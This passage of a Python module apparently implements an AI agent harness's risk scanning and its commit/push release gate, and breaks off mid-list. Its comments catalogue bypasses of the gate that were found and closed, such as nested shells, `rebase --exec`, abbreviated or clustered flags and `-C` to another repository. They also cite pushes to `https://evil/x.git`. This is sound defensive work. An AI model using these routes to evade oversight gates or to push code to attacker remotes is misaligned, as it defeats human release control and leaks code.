"""Compact turn-context rules, risk detection, and command/exit-code parsing."""

from __future__ import annotations

import os
import json
import re
from typing import Any

from .health import ProbeResult
from . import gitstate
from .settings import OrchestrateSettings


def _strip_quoted_regions(text: str) -> str:
    """Remove fenced code, indented code, tables and quoted blocks before risk scanning.

    The orchestrator receives subagent output and tool output inline in its user message. Scanned
    verbatim, a scout's audit table containing the word "authorization" auto-raised the lane and
    blocked the very work it was reporting on. Quoted material is evidence, not a request.
    """
    if not text:
        return ""
    out_lines: list[str] = []
    in_fence = False
    for line in text.splitlines():
        stripped = line.strip()
        if stripped.startswith("```") or stripped.startswith("~~~"):
            in_fence = not in_fence
            continue
        if in_fence:
            continue
        # Markdown table rows and block quotes are quoted material.
        if stripped.startswith("|") or stripped.startswith(">"):
            continue
        # Indented code blocks (4+ spaces / tab) are quoted verbatim content.
        if line[:4] == "    " or line[:1] == "\t":
            continue
        # Inline code spans.
        line = re.sub(r"`[^`]*`", " ", line)
        out_lines.append(line)
    return "\n".join(out_lines)


def detect_high_risk(user_text: str, patterns: list[str]) -> str | None:
    if not user_text:
        return None
    user_text = _strip_quoted_regions(user_text)
    if not user_text.strip():
        return None
    for pat in patterns:
        try:
            m = re.search(pat, user_text, flags=re.IGNORECASE)
        except re.error:
            continue
        if m:
            return m.group(0)
    return None


def extract_command(tool_args: Any) -> str:
    if isinstance(tool_args, str):
        return tool_args
    if isinstance(tool_args, dict):
        for key in ("command", "cmd", "script", "input"):
            val = tool_args.get(key)
            if isinstance(val, str) and val.strip():
                return val
    return ""


#: How many `bash -c '...'` layers to peel before matching. ONE was not enough: a nested wrapper
#: (`sh -c 'bash -c "git push --all"'`) was not recognised as a push AT ALL, so the gate never ran
#: on it. Command-string inspection is advisory by design, but it must at least see the obvious
#: nesting rather than being switched off by adding a second shell.
_MAX_SHELL_UNWRAP = 6


def _unwrap_shell(command: str, wrapper_pattern: str) -> str:
    """Peel nested `bash -c '<cmd>'` / `zsh -lc "<cmd>"` layers so the inner command is matched."""
    if not command or not wrapper_pattern:
        return command or ""
    current = command
    for _ in range(_MAX_SHELL_UNWRAP):
        try:
            m = re.match(wrapper_pattern, current)
        except re.error:
            return current
        if not m:
            return current
        inner = (m.group(1) or "").strip()
        # A quoted argument may itself be quoted again one level down.
        stripped = True
        while stripped and len(inner) >= 2 and inner[0] == inner[-1] and inner[0] in "'\"":
            inner = inner[1:-1].strip()
            stripped = False if inner[:1] not in ("'", '"') else True
        if not inner or inner == current:
            return current
        current = inner
    return current


def is_commit_or_push(command: str, pattern: str, wrapper_pattern: str = "") -> bool:
    """The pre-tool gate's predicate: does this command commit or push?

    This is the ONLY thing between the agent and an ungated commit, so it must not re-implement the
    decision. It once ran its own regex over the raw string while `is_git_commit`/`is_git_push` had
    learned about grouping, `--exec` payloads and commit-creating subcommands — so `(git commit -m x)`
    was detected but never gated, and `git cherry-pick` was gated by nothing at all.

    `pattern` is no longer used to decide. It is kept in the signature because callers and tests pass
    it; delegation to the two detectors is the single source of truth.
    """
    if not command:
        return False
    try:
        return bool(
            is_git_commit(command, wrapper_pattern) or is_git_push(command, wrapper_pattern)
        )
    except re.error:
        # A broken user-supplied pattern must fail CLOSED for a gate this consequential.
        return True


#: Shell constructs that wrap a command WITHOUT changing it: a subshell, a brace group, or an
#: `if/then` clause. Stripping these is what stops `(git commit -m x)` from being invisible to the
#: gate merely because a parenthesis precedes it. Command-string inspection is advisory by design,
#: but a single pair of brackets must not be enough to switch the whole control off.
_GROUP_CLAUSE = r"(?i)\b(?:if|elif|while|until)\b[^;\n]*\b(?:then|do)\b|\b(?:else|then|do|fi|done|esac)\b"


def _strip_shell_grouping(command: str) -> str:
    """Remove subshell / brace-group / if-clause wrappers around the matched command."""
    text = command
    # Leading subshell or brace opener, and a trailing closer.
    text = re.sub(r"(?m)^(\s*)[({]\s*", r"\1", text)
    text = re.sub(r"(?m)\s*[)}]\s*$", "", text)
    # `if true; then <cmd>; fi` -> `; <cmd>; `, likewise while/until/else.
    text = re.sub(_GROUP_CLAUSE, "; ", text)
    # Pass-through prefixes: `command git ...`, `builtin git ...`, `exec git ...`.
    text = re.sub(r"(?:^|[;&|\n])(\s*)(?:command|builtin|exec)\s+", r"\1", text)
    # Any remaining bracket at a segment boundary.
    text = re.sub(r"(?:^|[;&|\n])\s*[({]\s*", "; ", text)
    text = re.sub(r"\s*[)}]\s*(?:$|[;&|\n])", "; ", text)
    return text


#: `git rebase --exec "<payload>"` runs the payload once per commit in the range. The payload is a
#: full shell command, so `git rebase --exec "git commit --amend" HEAD~3` commits without the word
#: "commit" ever sitting at a segment start.
def _exec_payloads(command: str) -> list[str]:
    """Payloads `git rebase --exec` / `-x` will run on our behalf, one per commit in the range.

    Written as a TOKENIZER, not a regex, after a regex version produced both failure modes at once:
    it missed the attached form (`git rebase -x"git commit --amend"`, which commits with no release
    verdict) and it matched unrelated tools (`rg -x "git commit" docs/`, which made searching for the
    words "git commit" demand a release). Anchoring to a real `git ... rebase` segment and then
    reading its tokens fixes both, because the two cases differ in WHICH COMMAND is running, not in
    how `-x` is spelled.

    git accepts four spellings and all four are handled: `--exec CMD`, `--exec=CMD`, `-x CMD`,
    `-xCMD`.
    """
    out: list[str] = []
    for segment in re.split(r"[;&|\n]+", command or ""):
        tokens = _split_args(segment)
        if not tokens:
            continue
        # Find the git invocation, tolerating `-C <path>`, `-c k=v` and other pre-commands.
        gi = next((i for i, t in enumerate(tokens) if t.endswith("git") or t.endswith("git.exe")), None)
        if gi is None:
            continue
        i = gi + 1
        subcommand = ""
        while i < len(tokens):
            tok = tokens[i]
            if tok in ("-C", "-c", "--git-dir", "--work-tree", "--namespace", "--exec-path",
                       "--super-prefix", "--config-env"):
                i += 3 if tok == "--config-env" else 2
                continue
            if tok.startswith("-"):
                i += 1
                continue
            subcommand = tok
            break
        if subcommand not in ("rebase",):
            continue
        # Read the remaining tokens for -x / --exec, honouring both attached and separated forms.
        while i < len(tokens):
            tok = tokens[i]
            payload = ""
            if tok == "--exec" or tok == "-x":
                payload = tokens[i + 1] if i + 1 < len(tokens) else ""
                i += 2
            elif tok.startswith("--exec="):
                payload = tok[len("--exec="):]
                i += 1
            elif tok.startswith("-x") and not tok.startswith("--"):
                payload = tok[2:]
                i += 1
            else:
                i += 1
            if payload:
                out.append(payload)
    return out


def _split_args(text: str) -> list[str]:
    """Split a shell segment into argv, honouring single and double quotes.

    `shlex` would also process backslashes, which on Windows paths turns `C:\\x` into `C:x`; this
    only needs to keep quoted payloads together.
    """
    out: list[str] = []
    buf: list[str] = []
    quote = ""
    for ch in text:
        if quote:
            if ch == quote:
                quote = ""
            else:
                buf.append(ch)
            continue
        if ch in ("'", '"'):
            quote = ch
            continue
        if ch.isspace():
            if buf:
                out.append("".join(buf))
                buf = []
            continue
        buf.append(ch)
    if buf:
        out.append("".join(buf))
    return out


def is_git_commit(command: str, wrapper_pattern: str = "") -> bool:
    if not command:
        return False
    # A payload handed to `git rebase --exec` is a command in its own right.
    for payload in _exec_payloads(command):
        if is_git_commit(payload, wrapper_pattern):
            return True
    cmd = _strip_shell_grouping(_unwrap_shell(command, wrapper_pattern))
    # Subcommands that CREATE a commit without the word "commit": `git cherry-pick`,
    # `git revert`, `git am`, and the merge-producing forms of `merge`/`pull`. Each has a documented
    # way to NOT commit, and those spellings are excluded rather than refused — `git cherry-pick -n`
    # stages without committing and must not trip a gate meant for commits.
    if re.search(
        r"(?i)(?:^|[;&|\n]\s*)\s*(?:[A-Za-z_][A-Za-z0-9_]*=\S+\s+)*"
        r"(?:(?:\S*/)?git(?:\.exe)?)\s+(?:cherry-pick|revert|am)\b[^\n]*",
        cmd,
    ) and not re.search(r"(?i)(?:^|\s)(?:-n|--no-commit)\b", cmd):
        return True
    if re.search(
        r"(?i)(?:^|[;&|\n]\s*)\s*(?:[A-Za-z_][A-Za-z0-9_]*=\S+\s+)*"
        r"(?:(?:\S*/)?git(?:\.exe)?)\s+(?:merge|pull)\b[^\n]*",
        cmd,
    ) and not re.search(r"(?i)(?:^|\s)(?:--no-commit|--squash|--ff-only|--abort)\b", cmd):
        # NOTE: `--no-ff` is deliberately NOT in that list. It is the opposite of a no-commit
        # flag — it *forces* a merge commit even when a fast-forward was possible, so
        # `git merge --no-ff -m msg feat` creates history and must be gated.
        return True
    return bool(
        re.search(
            r"(?i)(?:^|[;&|\n]\s*)\s*(?:[A-Za-z_][A-Za-z0-9_]*=\S+\s+)*"
            r"(?:(?:\S*/)?git(?:\.exe)?)"
            r'(?:\s+(?:-[Cc]\s+(?:"[^"]+"|\'[^\']+\'|\S+)|--git-dir(?:=\S+|\s+\S+)|--work-tree(?:=\S+|\s+\S+)|--no-pager))*'
            r"\s+(?:commit|ci)\b",
            cmd,
        )
    )


def is_git_push(command: str, wrapper_pattern: str = "") -> bool:
    if not command:
        return False
    for payload in _exec_payloads(command):
        if is_git_push(payload, wrapper_pattern):
            return True
    cmd = _strip_shell_grouping(_unwrap_shell(command, wrapper_pattern))
    return bool(
        re.search(
            r"(?i)(?:^|[;&|\n]\s*)\s*(?:[A-Za-z_][A-Za-z0-9_]*=\S+\s+)*"
            r"(?:(?:\S*/)?git(?:\.exe)?)"
            r'(?:\s+(?:-[Cc]\s+(?:"[^"]+"|\'[^\']+\'|\S+)|--git-dir(?:=\S+|\s+\S+)|--work-tree(?:=\S+|\s+\S+)|--no-pager))*'
            r"\s+push\b",
            cmd,
        )
    )


#: Push flags that make the destination or the transmitted object ambiguous, or that rewrite
#: history. A high-lane release authorizes exactly one commit to exactly one branch, so these are
#: refused rather than guessed at.
_UNSAFE_PUSH_FLAGS = (
    "--all", "--mirror", "--tags", "--force", "-f", "--force-with-lease", "--delete", "-d",
    "--prune", "--set-upstream", "-u", "--follow-tags", "+",
    # NOT `--no-verify`, and deliberately NOT `-n`.
    #
    # On the push path `-n` is `--dry-run`, not `--no-verify` (verified: `git push -h` lists
    # "-n, --[no-]dry-run" and "--no-verify  bypass pre-push hook" as separate options), so refusing
    # `-n` would block a harmless dry run. And `--no-verify` only skips a repository pre-push hook,
    # which is not what enforces the release here: this gate runs as a Hermes pre_tool_call hook, so a
    # git hook is not a control it relies on. The commit path refuses `--no-verify` for its own
    # pre-existing reason; extending that to push protects nothing and breaks `--atomic`/`--verb`
    # style ordinary pushes tested in test_orchestrate.
)


#: Every long option `git push` understands that matters to authorization. Git accepts any
#: UNAMBIGUOUS PREFIX of a long option, so `--mir`, `--al`, `--forc`, `--tag` and `--set-up` are all
#: valid spellings of flags this module refuses — and every one of them slipped through a whole-token
#: comparison. Prefix expansion is what makes the deny-list meaningful.
_KNOWN_LONG_PUSH_FLAGS = (
    "--all", "--mirror", "--force", "--force-with-lease", "--force-if-includes",
    "--tags", "--delete", "--set-upstream", "--follow-tags", "--prune",
    "--atomic", "--dry-run", "--no-verify", "--porcelain", "--verbose", "--quiet",
    "--progress", "--no-progress", "--recurse-submodules", "--push-option", "--signed",
    "--repo", "--thin", "--no-thin", "--ipv4", "--ipv6",
)


def canonical_push_flag(flag: str) -> str:
    """Expand an abbreviated long option to its full spelling; leave anything else alone.

    Git accepts any unambiguous prefix of a long option, so a deny-list compared against whole tokens
    is defeated by typing fewer letters: `--mir`, `--al`, `--forc`, `--tag` all push exactly what
    their full spellings would. An ambiguous prefix is returned unchanged (git rejects those itself),
    and an unknown long option is returned as given so it cannot accidentally become a *safe* flag.
    """
    if not flag.startswith("--") or len(flag) <= 2:
        return flag
    name, sep, value = flag.partition("=")
    if name in _KNOWN_LONG_PUSH_FLAGS:
        return flag
    matches = [f for f in _KNOWN_LONG_PUSH_FLAGS if f.startswith(name)]
    if len(matches) == 1:
        return matches[0] + sep + value
    # An AMBIGUOUS prefix (`--forc` -> --force / --force-with-lease / --force-if-includes) is
    # resolved toward refusal: if any candidate is unsafe, treat the token as that one. Git would
    # reject the abbreviation anyway, but "cannot tell" must never read as "safe".
    unsafe = [f for f in matches if f in _UNSAFE_PUSH_FLAGS]
    if unsafe:
        return unsafe[0] + sep + value
    return flag


#: `git --<option> <value>` global options whose value is a SEPARATE token. Any of these, unhandled,
#: shifts the parse by one so the subcommand looks like the option's value and the push is never
#: inspected — `git --namespace evil push --force origin main` was authorized this way.
_GIT_OPTS_WITH_VALUE = frozenset({
    "--namespace", "--exec-path", "--super-prefix", "--config-env", "--attr-source",
})


_REDIRECT_DUP = re.compile(r"^\d*(?:>&|&>)\d+$")
_REDIRECT_BARE = re.compile(r"^\d*(?:&>>?|>>?|<)$")
_REDIRECT_ATTACHED = re.compile(r"^\d*(?:&>>?|>>?|<).+$")


def _strip_redirections(tokens: list[str]) -> list[str]:
    """Drop shell redirections (`2>&1`, `> /dev/null`, `&>/dev/null`) from an argv.

    A redirection is not an argument. The gate counted them as positionals, so a completely ordinary
    `git push origin main 2>&1` — two real positionals plus a stderr redirect — was refused with
    "a single push may name one remote and one branch", a false positive that blocks exactly the
    command the release authorizes. Three separate spellings reproduced it (`2>&1`, `> file`,
    `2> file`); `&> file` happened to slip through because the token starts with `&`.

    Removing redirections cannot hide a push target: a redirection names a FILE DESCRIPTOR or a file,
    never a remote or a branch, so the positional count only ever becomes more accurate.
    """
    out: list[str] = []
    skip_target = False
    for token in tokens:
        if skip_target:
            skip_target = False
            continue
        if _REDIRECT_DUP.match(token):
            continue
        if _REDIRECT_BARE.match(token):
            # A bare operator consumes the NEXT token as its file/target.
            skip_target = True
            continue
        if _REDIRECT_ATTACHED.match(token):
            continue
        out.append(token)
    return out


def push_authorization_problem(command: str, repo_hint: str | None, approved_sha: str) -> str | None:
    """Why this push is not authorized, or None when it may proceed.

    The release binds ONE commit SHA to ONE remote and ONE branch. Anything that could transmit a
    different object (a refspec colon, `--all`, a force, a delete) or that cannot be resolved to a
    local branch is refused with a reason rather than approved on a guess.
    """
    cmd = _strip_shell_grouping(_unwrap_shell(command, r"(?i)^\s*(?:ba|z|fi|k|da)?sh(?:\.exe)?\s+-[a-z]*c\s+(.+)$"))
    for segment in re.split(r"[;&|]+", cmd):
        if "push" not in segment:
            continue
        # Shell redirections are not arguments; see `_strip_redirections` for the false refusals
        # that counting them caused.
        tokens = _strip_redirections(segment.strip().split())
        # Drop the leading git invocation and any -C <path> / -c k=v pre-commands.
        idx = next((i for i, t in enumerate(tokens) if t.endswith("git") or t.endswith("git.exe")), None)
        if idx is None:
            return "could not find the git invocation in the push command"
        rest = tokens[idx + 1 :]
        #: A `-C <path>` prefix selects WHICH repository is pushed. It was stripped and thrown away,
        #: so releasing repo A and pushing repo B passed: `rev_parse_ref(branch, repo_hint)` resolved
        #: the branch in A while `git` actually pushed B's HEAD. Remember it and require it to be the
        #: released repo.
        cwd_override = None
        git_dir_override = None
        while rest:
            # `--git-dir=X` / `--work-tree=X` are ONE token, not a flag plus a value. Stripping only
            # the bare `-C x` / `--git-dir x` form left the attached form in `rest`, where it stopped
            # `rest[0] == "push"` from matching, the segment was skipped as "not a push", and
            # `git --git-dir=.git push --all` was AUTHORIZED with no flag check at all.
            head = rest[0].split("=", 1)[0]
            if head in ("--git-dir", "--work-tree"):
                # Same defect `-C` had: the value was DISCARDED, so `git --git-dir=<other>/.git push`
                # passed inspection and pushed another repository's HEAD into the released remote —
                # end-to-end verified. Capture it and require it to belong to the released repo.
                if "=" in rest[0]:
                    value = rest[0].split("=", 1)[1]
                    rest = rest[1:]
                else:
                    value = rest[1] if len(rest) > 1 else ""
                    rest = rest[2:]
                if head == "--git-dir" and value:
                    git_dir_override = value
                continue
            # Options that take a SEPARATE value. Without this, `git --namespace evil push --force`
            # consumed `--namespace` as a bare pre-command flag, treated `evil` as the subcommand,
            # never found `push`, skipped the segment as "not a push", and authorized a force-push.
            if (rest[0].split("=", 1)[0] in _GIT_OPTS_WITH_VALUE
                    and "=" not in rest[0] and len(rest) > 1):
                rest = rest[2:]
                continue
            if rest[0] == "-C" and len(rest) >= 2:
                # ACCUMULATE. git applies every `-C` in order from the process cwd, so keeping only
                # the last one let `git -C <other> -C . push` record `.` and pass inspection while
                # git still pushed <other>.
                cwd_override = (f"{cwd_override}{os.pathsep}{rest[1]}"
                                if cwd_override else rest[1])
                rest = rest[2:]
                continue
            if rest[0].startswith("-C") and rest[0] != "-C":
                chunk = rest[0][2:]
                cwd_override = (f"{cwd_override}{os.pathsep}{chunk}"
                                if cwd_override else chunk)
                rest = rest[1:]
                continue
            if rest[0] == "-c":
                rest = rest[2:]
                continue
            # Any other pre-command option (`--no-pager`, `--exec-path=...`) sits BEFORE `push`, so
            # skip it too; otherwise it is counted as a positional and the push goes uninspected.
            if rest[0].startswith("-") and "push" not in rest[0]:
                rest = rest[1:]
                continue
            break
        if rest and rest[0] == "push":
            rest = rest[1:]
        elif rest and "push" in segment:
            # This segment merely CONTAINS the word "push" (e.g. `git commit -m "push fix"`), so it
            # is not a push at all. The old code fell through and counted positionals from a
            # non-push command, refusing a legitimate later `git push` with a bogus reason.
            continue
        for raw_flag in rest:
            flag = canonical_push_flag(raw_flag)
            if flag.startswith("-"):
                # `flag in _UNSAFE_PUSH_FLAGS` compares WHOLE tokens, so clustered short flags
                # (`-fu`, `-uf`, `-fq`, `-dfu`) never matched `-f`/`-u`/`-d` and silently passed.
                # `git push -fu` really does force-push. Any single-dash token is decomposed into
                # its short flags and each is checked.
                unsafe = flag in _UNSAFE_PUSH_FLAGS or flag.startswith("--force")
                if not unsafe and not flag.startswith("--"):
                    letters = flag.lstrip("-")
                    # A value attached to a short flag (`-o foo`, `--push-option=bar`) is not a
                    # flag cluster, but for the ones in this list the letter alone is decisive.
                    unsafe = any(f"-{ch}" in _UNSAFE_PUSH_FLAGS for ch in letters)
                if unsafe:
                    return (
                        f"`{flag}` is not authorized in the high lane: a release covers exactly one "
                        f"commit to one branch. Push it explicitly, e.g. `git push origin <branch>`."
                    )
            elif ":" in flag:
                # A colon positional is ALWAYS a refspec: git refuses a colon in a remote NAME
                # ("fatal: 'v1:2' is not a valid remote name"), so there is no legitimate remote this
                # could be. A refspec rebinds the destination, which the release never covered.
                return (
                    f"refspec `{flag}` selects its own source/destination, so the pushed commit "
                    f"cannot be verified. Use `git push <remote> <branch>`."
                )
            elif flag.startswith("+"):
                # `+<refspec>` is the shorthand for a forced update. "+" sits in the unsafe list but
                # was only consulted under `flag.startswith("-")`, so it was dead there and this
                # branch never saw `+master` either (no colon).
                return (
                    f"`{flag}` forces the update (the `+` prefix), which a high-lane release does "
                    f"not authorize. Push the released commit without forcing."
                )
        positionals = [t for t in rest if not t.startswith("-")]
        if len(positionals) > 2:
            return "a single push may name one remote and one branch in the high lane"
        if not repo_hint:
            return "no released repository is recorded for this conversation"
        #: Resolve the repository the command will ACTUALLY operate on, and require it to be the
        #: released one. Three separate escapes are closed here, each reproduced end-to-end:
        #:   - `-C <other>`          selected another repo and the path was thrown away.
        #:   - `git -C B -C .`       keeps only the LAST `-C`, but git applies them CUMULATIVELY from
        #:                           the real cwd, so `-C B` then `-C .` still lands in B.
        #:   - a RELATIVE `-C`       was resolved against the released repo (not the process cwd), so
        #:                           `-C .` compared equal while git used the gateway's cwd.
        if cwd_override is not None or git_dir_override:
            try:
                import os as _os

                released = _os.path.realpath(repo_hint)
                resolved = _os.path.realpath(_os.getcwd())
                for chunk in (cwd_override or "").split(_os.pathsep) if cwd_override else []:
                    if chunk:
                        resolved = _os.path.realpath(_os.path.join(resolved, chunk))
                if git_dir_override:
                    # `--git-dir` points at a .git DIRECTORY; compare its parent.
                    gd = _os.path.realpath(_os.path.join(resolved, git_dir_override))
                    resolved = _os.path.dirname(gd) if _os.path.basename(gd) == ".git" else gd
                # The target must BE the released repo or sit INSIDE it (a legitimate push from a
                # subdirectory). It must never be an ANCESTOR: `git -C . push` from the released
                # repo's PARENT was accepted by the reverse comparison, and that is a different
                # repository — which is exactly the escape being closed.
                same = resolved == released or resolved.startswith(released + _os.sep)
            except Exception:
                same = False
            if not same:
                where = f"-C {cwd_override}" if cwd_override is not None else f"--git-dir {git_dir_override}"
                return (f"`{where}` operates on a different repository than the released one "
                        f"({repo_hint}). Release in that repository first.")
        if positionals:
            # The remote must be a CONFIGURED remote NAME, not a destination the command invents.
            # `git push /tmp/attacker.git main` and `git push https://evil/x.git main` were both
            # AUTHORIZED: the SHA proves which COMMIT moves, never where it lands.
            #
            # Ask git rather than pattern-match the string. A pattern list is both incomplete (it
            # missed Windows `C:\repo` and any relative path without a leading dot) and prone to
            # refusing a legitimate remote whose name merely looks unusual.
            remote = positionals[0]
            if not gitstate.remote_exists(remote, repo_hint):
                return (f"`{remote}` is not a configured remote in the released repository. A "
                        f"release authorizes a push to a remote NAME (e.g. `origin`); a URL or a "
                        f"filesystem path sends the commit somewhere the release never covered.")
        branch = positionals[1] if len(positionals) == 2 else None
        if branch:
            head = gitstate.rev_parse_ref(branch, repo_hint)
            if not head:
                return f"`{branch}` does not resolve to a commit in the released repository"
        else:
            # `git push` and `git push <remote>` name no branch, so they push whatever the current
            # HEAD is. Skipping verification here let an unreleased commit ride an old approval —
            # bind the bare form to HEAD instead of approving it on a guess.
            head = gitstate.rev_parse_head(repo_hint)
            if not head:
                return "the released repository has no HEAD commit to verify against the release"
        # approved_sha must be a prefix of the ACTUAL head, minimum 7 chars. The old check was
        # `head.startswith(approved_sha)`, which accepted a one-character approval. Comparing the
        # other way too would be worse: `real_head + "ffff"` is not the pushed commit, and accepting
        # it authorizes a SHA the release never saw.
        if len(approved_sha) < 7 or not head.startswith(approved_sha):
            return (
                f"the released commit is {approved_sha[:12]}, but "
                f"{'`' + branch + '` points at ' if branch else 'HEAD is '}{head[:12]}. "
                "Push the released commit, or release the new one with judge_check."
            )
        # IMPORTANT: keep inspecting the remaining segments. Returning None here authorized the
        # WHOLE command from the first good segment, so `git push origin main && git push -f ...`
        # (and `; git push --all`) passed inspection and then executed the second, unsafe half.
    return None


def scope_violation(tool_args: Any, conv: dict[str, Any]) -> str | None:
    """Retired: the per-edit scope gate was removed.

    It blocked edits whose path was not in the file list the judge was shown, which is a per-edit
    plan gate under another name — and it made the documented contract ("no plan gate; the release
    gate is the control") false. Kept as a no-op so an older state.json carrying
    ``plan_scope_files`` cannot resurrect the block.
    """
    return None


def is_test_or_build_command(command: str, pattern: str, wrapper_pattern: str = "") -> bool:
    """Whether this runs a test/build command.

    Unwraps a shell wrapper first, like is_git_commit/is_git_push. Without it, `bash -c 'npm test'`
    did not match, so runtime.on_post_tool_call never incremented `consecutive_failures` for
    wrapped runs and the escalation ladder never fired on those real failures.
    """
    if not command:
        return False
    cmd = _unwrap_shell(command, wrapper_pattern)
    return bool(re.search(pattern, cmd))


def extract_exit_code(result: Any) -> int | None:
    data = result
    if isinstance(result, str):
        stripped = result.strip()
        if stripped.startswith("{") and stripped.endswith("}"):
            try:
                data = json.loads(stripped)
            except Exception:
                data = result

    if isinstance(data, dict):
        for key in ("exit_code", "returncode", "return_code", "exitCode", "code"):
            if key in data and isinstance(data[key], (int, float)):
                return int(data[key])
        if data.get("status") in ("error", "failed"):
            return 1
        if data.get("status") in ("ok", "success"):
            return 0
        text_blob = " ".join(
            str(data.get(k, "")) for k in ("output", "stdout", "stderr", "message", "error")
        )
    else:
        text_blob = str(result or "")

    for pat in (
        r"(?i)exit(?:\s+code|\s+status)?\s*[:=]\s*(-?\d+)",
        r"(?i)returned\s+non-zero\s+exit\s+status\s+(-?\d+)",
        r"(?i)returncode\s*[:=]\s*(-?\d+)",
    ):
        m = re.search(pat, text_blob)
        if m:
            try:
                return int(m.group(1))
            except ValueError:
                pass
    return None


def _coerce_counter(value: Any, default: int = 0) -> int:
    """Read a persisted counter that may be corrupt, never raising.

    `build_turn_context` calls `int(conv.get(...))` on values written by an older version, a partial
    write, or a hand-edited state.json. `int("abc")` raises ValueError and `int(None)` raises
    TypeError — inside `on_pre_llm_call`, which means EVERY turn fails and the conversation is
    bricked until someone edits the file by hand. A counter is bookkeeping: unreadable means 0.
    """
    if isinstance(value, bool):
        return int(value)
    if isinstance(value, int):
        return value
    if isinstance(value, float):
        # NaN (`value != value`) and inf/-inf both have no integer value. `int(inf)` raises
        # OverflowError, which is NOT a ValueError, so the original `except ValueError` let it
        # through and a single `1e999` in state.json re-bricked every turn.
        if value != value or value in (float("inf"), float("-inf")):
            return default
        try:
            return int(value)
        except (OverflowError, ValueError):
            return default
    if isinstance(value, str):
        try:
            return int(value.strip() or default)
        except (TypeError, ValueError, OverflowError):
            try:
                return int(float(value.strip()))
            except (TypeError, ValueError, OverflowError):
                return default
    return default


def _local_window_label(settings: Any) -> str:
    """The local window as the ENDPOINT reports it, e.g. "512k" or "512k/256k".

    A hardcoded `local_context_window` here quoted a stale figure after every re-provision (this host
    went 256k -> 512k), so the banner told the operator to plan for half the context they had. Uses the
    live value when known, the largest of them, and falls back to the configured number otherwise.
    """
    live = []
    for name in (settings.local_alias_names() or []):
        ctx, _src = settings.effective_context_length(name)
        if ctx:
            live.append(int(ctx))
    if not live:
        return "—"
    big = max(live)
    return f"{big // 1024}k"


def _judge_alias_label(settings: Any) -> str:
    """Name the alias the judge ACTUALLY runs on, from the alias table.

    The banner used to claim `sol` unconditionally; once `judge_alias` is configurable that became a
    lie for any install pointing it elsewhere. An unresolvable alias is stated as such — that is the
    one case where the operator most needs the banner to tell the truth.
    """
    try:
        route = settings.judge_route()
    except Exception:
        return f"`{getattr(settings, 'judge_alias', '?')}` (UNCONFIGURED — judge calls will fail)"
    ctx_len = route.get("context_length")
    ctx_txt = f", {int(ctx_len):,} ctx" if isinstance(ctx_len, int) and ctx_len > 0 else ""
    return f"`{route.get('name')}` ({route.get('model') or '?'}{ctx_txt})"


def build_turn_context(
    conv: dict[str, Any],
    budget: dict[str, Any],
    settings: OrchestrateSettings,
    unlocked: bool,
    basalt_probe: ProbeResult | None = None,
    auto_raised_match: str | None = None,
) -> str:
    lane = conv.get("lane", "standard")
    release_ok = conv.get("release_verdict") == "release"
    fails = _coerce_counter(conv.get("consecutive_failures", 0))
    stops = _coerce_counter(conv.get("stop_count", 0))
    cap = settings.max_parallel_subagents

    # Derive the free-alias cap label from settings (period + billing class -> unit), so the banner
    # never hardcodes "1000/month". flint and beam are request caps per day; solar (if present) is a
    # token/usage allowance — a different unit.
    try:
        from .settings import normalize_billing as _nb
    except Exception:  # pragma: no cover
        from settings import normalize_billing as _nb  # type: ignore

    def _cap_label(alias: str, count: Any) -> str:
        period = str((settings.free_alias_cap_period or {}).get(alias, "month")).lower()
        window = {"day": "day", "month": "month", "cycle": "billing cycle"}.get(period, period)
        declared = None
        for a in (settings.aliases or []):
            if str(a.get("name")) == alias:
                declared = a.get("billing")
                break
        if declared is None:
            try:
                from .settings import DEFAULT_BILLING as _DB
            except Exception:  # pragma: no cover
                from settings import DEFAULT_BILLING as _DB  # type: ignore
            declared = _DB.get(alias)
        cls = _nb(declared)
        unit = "tokens" if cls == "usage_cap" else "requests"
        # "per day" rather than "1000 requests/day": the banner is read as prose by an agent deciding
        # whether it can afford a fan-out, and a slash form reads like a file path at a glance.
        return f"{count} {unit} per {window}"

    # ONE label for the whole supplemental rung, read from the configured caps rather than from two
    # named aliases: the rung is whatever the operator designated, and each member states its own cap.
    supplemental_cap_label = ", ".join(
        f"{alias} {_cap_label(alias, int(count or 0))}"
        for alias, count in (settings.free_alias_monthly_cap or {}).items()
        if int(count or 0) > 0
        and str(alias) in set(settings.aliases_in_category("supplemental"))
    ) or "no plugin cap"

    basalt_online = True if basalt_probe is None else basalt_probe.online
    if basalt_online:
        # State the SHAPE of local capacity, not one number: the aliases differ (qwen4 is configured
        # for several parallel tasks, swift for one) and the engine is LAZY-LOADED, so `/slots`
        # reports nothing until the first prompt. A single hardcoded slot count was wrong in both
        # directions — it forbid parallelism the rig had, and it implied a fixed ceiling that the
        # live probe actually decides.
        local_aliases = settings.local_alias_names()
        shapes = []
        for name in local_aliases or ["qwen4"]:
            ch, _src = settings.effective_channels(name)
            shapes.append(f"{name}={ch or '?'}")
        # Report the LOCAL WINDOW PER ALIAS from the endpoint, not one stored number. The engine owns
        # this figure; a re-provision changes it (measured here: 262,144 -> 524,288) and a banner that
        # quotes the stale value tells the operator to plan for half the context they have.
        window_parts: list[str] = []
        for name in settings.local_alias_names():
            ctx, src = settings.effective_context_length(name)
            if ctx:
                window_parts.append(f"{name}={ctx // 1024}k" + ("" if src == "endpoint" else "*"))
        windows = ", ".join(window_parts) or f"{_local_window_label(settings)} ctx"
        local_line = (
            f"Local Basalt: ONLINE ({windows}, free; "
            f"parallel tasks per alias: {', '.join(shapes)} — lazy-loaded, so /slots is empty until "
            f"the first prompt; the router reads the live count and queues whatever exceeds it; "
            f"up to {cap} subagents may be assigned) — "
            "reserve `scout`/`worker` strictly for read-only research & explicitly mapped edits (no heavy thinking)."
        )
    else:
        local_line = (
            f"Local Basalt: OFFLINE ({settings.basalt_health_url} not responding) — "
            "skip the local rung; by DEFAULT its work (read-only research, mapped edits) runs on the "
            "`supplemental` rung, whose aliases are capped but free — an ALTERNATIVE at the same "
            "intelligence class. The `main` rung (long-context synthesis, multi-file reasoning) is "
            "unaffected. "
            "Check /orchestrate probe for the routes actually in force; `offline_role_aliases` can override."
        )

    _local_names = ", ".join(settings.local_alias_names()) or "none designated"
    _supp_names = ", ".join(settings.aliases_in_category("supplemental")) or "none designated"
    _main_names = ", ".join(settings.aliases_in_category("main")) or "none designated"
    _vision_names = ", ".join(settings.vision_capable_aliases()) or "none declared"

    lines: list[str] = [
        "[orchestrate mode ON]",
        (
            f"Lane: {lane} | Release gate: {'RELEASED' if release_ok else 'PENDING'} | "
            f"Gates: {'UNLOCKED (this conversation)' if unlocked else 'ENFORCED'} | "
            f"Judge (judge_plan/judge_check): {budget.get('summary') or 'uncapped'}"
        ),
        local_line,
        (
